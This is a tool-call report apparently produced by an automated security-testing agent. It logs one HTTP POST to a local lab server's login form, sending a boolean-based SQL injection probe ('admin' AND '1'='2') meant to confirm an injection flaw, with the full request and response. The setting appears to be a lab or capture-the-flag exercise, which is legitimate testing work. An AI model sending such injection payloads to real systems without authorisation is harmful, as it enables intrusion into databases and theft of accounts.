# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: sqli_false_confirm_and_1eq2
- **Call ID**: 3KZueTzaQYIJm7uK3KiNjvMPbC7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin' AND '1'='2&password=x&submit=submit
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32812/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32812/index.php)
[info] request packet (310 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32812
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 61

username=admin%27+AND+%271%27%3D%272&password=x&submit=submit
[info] remote 127.0.0.1:32812 is open
[info] dns: 295ns, connect: 377.119µs, server: 1.721584ms, total: 2.479019ms
[info] response: HTTP/1.1 200 OK (body size: 23)
[info] request packet [size:310] saved to /home/djx/yakit-projects/temp/http-request-160526997.txt
[info] response packet [size:339] saved to /home/djx/yakit-projects/temp/http-response-974968294.txt
[info] response packet (339 bytes):
HTTP/1.1 200 OK
Date: Wed, 09 Dec 2026 03:58:26 GMT
Server: Apache/2.4.41 (Ubuntu)
Set-Cookie: PHPSESSID=mculbgrlgl0q2t3crrmir1pc0l; path=/
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
Content-Type: text/html; charset=utf-8
Content-Length: 23

{"response":"username"}
``````````

## STDERR

(empty)
